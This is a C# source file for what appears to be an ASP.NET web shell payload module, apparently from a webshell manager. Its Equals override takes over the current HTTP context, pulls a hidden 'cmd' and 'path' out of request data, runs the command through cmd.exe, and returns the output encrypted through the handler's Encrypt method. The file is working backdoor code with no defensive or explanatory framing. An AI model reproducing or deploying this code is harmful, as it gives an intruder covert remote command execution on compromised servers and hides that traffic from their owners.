using System;
using System.Web;
using System.Reflection;
using System.Text;
using System.Collections.Generic;
using System.IO;
using System.Diagnostics;
using System.Collections;
public class U
{
    static HttpContext C;
    static object T;
    static string B(string s) { return Convert.ToBase64String(Encoding.UTF8.GetBytes(s)); }
    static Dictionary<string, string> P()
    {
        Dictionary<string, string> d = new Dictionary<string, string>();
        byte[] pl = (byte[])C.Items["k1"];
        string s = Encoding.UTF8.GetString(pl);
        int i = s.LastIndexOf("~~~~~~");
        if (i < 0) { return d; }
        foreach (string kv in s.Substring(i + 6).Split(','))
        {
            int c = kv.IndexOf(':');
            if (c > 0) { d[kv.Substring(0, c)] = Encoding.UTF8.GetString(Convert.FromBase64String(kv.Substring(c + 1))); }
        }
        return d;
    }
    static void Out(string json)
    {
        MethodInfo enc = T.GetType().GetMethod("Encrypt", BindingFlags.Instance | BindingFlags.NonPublic | BindingFlags.Public);
        byte[] r = (byte[])enc.Invoke(T, new object[] { Encoding.UTF8.GetBytes(json) });
        C.Response.OutputStream.Write(r, 0, r.Length);
        C.Response.OutputStream.Flush();
    }
    public override bool Equals(object o)
    {
        C = HttpContext.Current;
        T = (o is HttpContext) ? ((HttpContext)o).Handler : o;
        string output = "";
        string status = "success";
        try
        {
            Dictionary<string, string> p = P();
            string cmd = p.ContainsKey("cmd") ? p["cmd"] : "";
            string path = p.ContainsKey("path") ? p["path"] : "";
            ProcessStartInfo psi = new ProcessStartInfo("cmd.exe", "/c " + cmd);
            psi.RedirectStandardOutput = true;
            psi.RedirectStandardError = true;
            psi.UseShellExecute = false;
            psi.CreateNoWindow = true;
            psi.StandardOutputEncoding = Encoding.Default;
            if (path.Length > 0 && Directory.Exists(path)) { psi.WorkingDirectory = path; }
            Process pr = Process.Start(psi);
            output = pr.StandardOutput.ReadToEnd() + pr.StandardError.ReadToEnd();
            pr.WaitForExit();
        }
        catch (Exception e) { status = "fail"; output = e.Message; }
        try { Out("{\"status\":\"" + B(status) + "\",\"msg\":\"" + B(output) + "\"}"); } catch { }
        return true;
    }
    public override int GetHashCode() { return 1; }
}
